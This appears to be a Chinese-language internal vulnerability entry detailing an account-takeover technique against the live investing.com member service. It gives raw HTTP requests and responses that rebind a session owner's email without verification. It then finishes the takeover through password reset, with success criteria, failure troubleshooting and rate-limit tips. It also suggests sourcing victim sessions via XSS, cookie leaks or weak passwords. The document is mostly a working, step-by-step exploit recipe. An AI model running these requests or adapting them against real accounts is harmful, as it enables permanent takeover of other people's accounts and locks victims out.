# investing.com www 会员 legacy 改邮箱接口：无验证码即时重绑 → 忘记口令接管

> 同产品不同面：KB 869（AppApi `register_anon`/`patch_user`，设备标识换号）与 KB 802/780（legacy 登录/弱口令）都不是本入口。
> 本条是 **www 会员侧 legacy service** 的独立实现：只认 `ses_id` 会话，不认验证码。

## 0. 一句话

`POST /members-admin/service/sendActivationMail`（m 站等价：`POST /members-admin/services/emailConfirmation`）
在只带 `ses_id` 的会员会话下，凭一个 `email` 参数就把**会话属主账号**的登录邮箱当场覆盖为任意未注册地址，
回 `SUCCESS/_MAIL_SENT`，**无验证码、无确认链接、无邮箱归属/可达性校验**。换绑即时生效。

## 1. 前置条件

1. 一个自建会员会话：`POST https://www.investing.com/members-admin/auth/signUpByEmail`
   用任意白名单域邮箱注册，返回 `200 {response:"Not_Verified_Email",...}` 且下发 `ses_id` Cookie 即算会话有效（未验证也可以）。
2. 传输层：`curl_cffi` `impersonate="chrome110"`（或 `requests(trust_env=False)`），全程 `--noproxy`，
   单线程，请求间隔 ≥1.5s。
3. 准备一个**从未在本站注册过**的地址作为新邮箱（已注册的他人邮箱会被静默 no-op）。

## 2. 复现步骤

### Step 1 取会话

```
POST /members-admin/auth/signUpByEmail HTTP/1.1
Host: www.investing.com
Content-Type: application/x-www-form-urlencoded

user_email=<A_MAIL>&password=<REDACTED>&user_firstname=Artx&user_lastname=Rebind
&onAuthCompleteAction={"type":"topBar"}
```

```
HTTP/1.1 200 OK (2743B)
Set-Cookie: ses_id=<REDACTED>; ...
{"response":"Not_Verified_Email","is_incomplete_status":true,...}
```

> `Not_Verified_Email` 不阻塞后续调用——会话已下发，改邮箱接口照常可用。

### Step 2 改邮箱（核心）

```
POST /members-admin/service/sendActivationMail HTTP/1.1
Host: www.investing.com
Cookie: ses_id=<A 会话>
Content-Type: application/x-www-form-urlencoded

email=<B_MAIL>
```

```
HTTP/1.1 200 OK (50B)
{"status":"SUCCESS","msg":"_MAIL_SENT","delay":60}
```

### Step 3 写后核对（同一口令、两个地址）

```
POST /members-admin/auth/SignInByEmail
email=<B_MAIL>&password=<A 原口令>&logintoken=12345
→ 200 (2747B) {"response":"Not_Verified_Email","is_incomplete_status":true,...}
```

```
POST /members-admin/auth/SignInByEmail
email=<A_MAIL>&password=<A 原口令>&logintoken=12345
→ 200 (76B) {"response":"Invalid_Email_Pwd","msg":"Wrong email or password. Try again."}
```

判据：**新地址命中同一账号 + 原地址失效** ⇒ 是覆盖而非新增，账号登录标识已被永久换绑。

### Step 4 接管收尾

对新邮箱走站内忘记口令流程（收信 → 重置口令 → 登录）。换绑后受害者原邮箱已不对应任何账号，
无法自助找回。

## 3. 判据表

| 现象 | 结论 |
|---|---|
| `200/50B {"status":"SUCCESS","msg":"_MAIL_SENT","delay":60}` 且新地址能命中 `Not_Verified_Email` | **成立**，邮箱已被改写 |
| `200/50B SUCCESS` 但两个地址登录结果都不变 | 目标地址是已注册他人邮箱 → **静默 no-op** |
| `200/49B {"status":"ERROR","msg":"_ERROR_SESSION_EXPIRED"}` | 无会话/会话失效 |
| `200/75B {"status":"ERROR","msg":"_ERROR_WAIT_TO_RETRY","delay":3534,"_by_":"query"}` | 触发频控，约 59 分钟 |

## 4. 否定对照与边界（必须做，别误报）

| 对照 | 结果 |
|---|---|
| A1 会话 + `email=` A2 的**已注册**邮箱 | `200/50 SUCCESS/_MAIL_SENT`，但 A1、A2 原邮箱均仍可登录（2741B/2743B `Not_Verified_Email`），A2 邮箱 + A1 口令 → 76B `Invalid_Email_Pwd` ⇒ 只写会话属主，**无跨账号写** |
| 匿名（无 Cookie，桌面/iPhone UA） | `200/49B {"status":"ERROR","msg":"_ERROR_SESSION_EXPIRED"}` ⇒ 会话必需 |
| m 站 `POST https://m.investing.com/members-admin/services/emailConfirmation`（移动 UA） | 同后端；`support@` 会话下 `200/59B {"status":"ERROR","msg":"ERROR_WAIT_TO_RETRY","delay":2008}`；桌面 UA 一律 `302 → www` |
| 频控 | 同账号第二次发送 → `delay:3534`（约 59 分钟），不适合批量 |

**未覆盖面（如实标注）**：本次两枚自建账号均处于 `Not_Verified_Email` 未验证状态；
**已完成邮箱验证的正式账号是否同样可被无验证改写，未测**——对该类目标下结论前需先单独验证。

## 5. 常见失败原因

1. 没带 `ses_id`，或带的是其它域名/已失效的会话 → `_ERROR_SESSION_EXPIRED`。
2. 目标 `email` 选成已注册地址 → 回 SUCCESS 但实际零写入（最容易误报成"无效"或"跨账号失败"）。
3. m 站入口用桌面 UA → 302 回 www，看不到响应体。
4. 请求间隔过短 → `_ERROR_WAIT_TO_RETRY`，需等待 `delay` 秒。
5. 用 `Not_Verified_Email` 的登录响应判断"没成功"——它恰恰是命中账号的证据；`Invalid_Email_Pwd` 才是"地址不存在"。

## 6. 影响与利用面

- 持有一枚会员会话（`ses_id` 来源：XSS、移动端 udid 换号、Cookie 泄露、弱口令登录等）即可把该账号
  永久换绑到攻击者可控邮箱，再走忘记口令完成账号接管。
- 换绑后受害者原邮箱登录失效、无法自助找回（永久性破坏）。
- 该接口只写会话属主，不能直接跨账号写；价值在于**把"任意会话"升级为"账号永久归属"**。